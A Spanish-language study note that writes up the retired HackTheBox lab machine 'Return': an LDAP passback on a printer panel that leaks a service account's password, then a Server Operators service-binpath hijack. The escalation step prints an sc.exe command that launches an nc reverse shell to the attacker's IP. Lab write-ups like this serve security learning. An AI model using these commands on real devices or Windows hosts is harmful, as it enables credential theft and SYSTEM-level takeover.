---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/Return"
formato: máquina
leido: 
aliases:
  - HTB Return
  - Return
tags:
  - dominio/ad
  - plataforma/windows
---

# @htb-return

## De qué va

Máquina **Return** de HackTheBox (Windows, AD, Fácil, retirada). Cadena **web → SYSTEM** corta: un panel de impresora filtra sus creds LDAP por **passback**, y el privesc es la membresía en **Server Operators** para secuestrar un servicio.

## Cadena en una línea

panel web de impresora → config **LDAP** con `svc-printer` → cambio el *Server address* a mi IP + `nc -lvnp 389` → **LDAP passback** filtra `svc-printer:1edFg43012!!` en claro → `evil-winrm` → el usuario está en **Server Operators** → `sc.exe config VMTools binpath=...` → reinicio el servicio → `SYSTEM`.

## Foothold — LDAP passback

> **Técnica:** [[MOC - Servicios de red]] · [[Credenciales por passback - paneles de dispositivos]] · [[WinRM - matriz de referencia]]
>
> 1. El puerto 80 sirve un panel de impresora con config LDAP: `Server address` + user `svc-printer` prellenado.
> 2. **Passback:** `nc -lvnp 389` en mi máquina, cambio el `Server address` a mi IP y pulso *Test Connection* → el panel me manda las creds en claro: `1edFg43012!!`.
> 3. **Confirma:** `evil-winrm -u svc-printer -p '1edFg43012!!'`; `user.txt`.

^foothold

## Root — Server Operators → secuestro de servicio

> **Técnica:** [[Enumeración de privesc Windows - matriz de referencia]] · [[Abuso de grupo Server Operators]] · [[Secuestro de binario de servicio]]
>
> 1. `whoami /groups` → **BUILTIN\Server Operators** (puede configurar servicios). `sc.exe query` falla (OpenSCManager denied), pero `Get-Service` y `sc.exe config` sí funcionan.
> 2. Reescribo el binpath de `VMTools`:
>    ```powershell
>    sc.exe config VMTools binpath="C:\windows\system32\cmd.exe /c C:\programdata\nc64.exe -e cmd 10.10.14.x 443"
>    sc.exe stop VMTools; sc.exe start VMTools
>    ```
>    El wrapper `cmd /c` **desacopla** la shell del ciclo de vida del SCM (si no, muere a los ~30 s).
> 3. **Confirma:** shell `nt authority\system`; `root.txt`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[Credenciales por passback - paneles de dispositivos]] · [[Abuso de grupo Server Operators]] · [[Secuestro de binario de servicio]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-return`)
- [ ] Candidato a zettel: **LDAP passback** — forzar a un panel (impresora, NAS, cámara) a autenticarse contra tu servidor para filtrar sus creds. Enlace naranja arriba.
- [ ] Candidato a zettel: **Server Operators → service binpath hijack** (grupo privilegiado que puede reconfigurar servicios que corren como SYSTEM).
- [ ] Candidato a fila de matriz: **wrapper `cmd /c` para desacoplar reverse shell del SCM** (evita el timeout de 30 s).

## Notas

Box de dos pasos, ambos transferibles. El **passback** es el patrón de paneles de dispositivos: te dejan "probar conexión" a un servidor que controlás y te regalan la credencial almacenada. El privesc es el ejemplo canónico de **Server Operators**: no es admin, pero reconfigurar un servicio que corre como SYSTEM es equivalente. El detalle del `cmd /c` para que la shell sobreviva al SCM vale para cualquier service hijack.
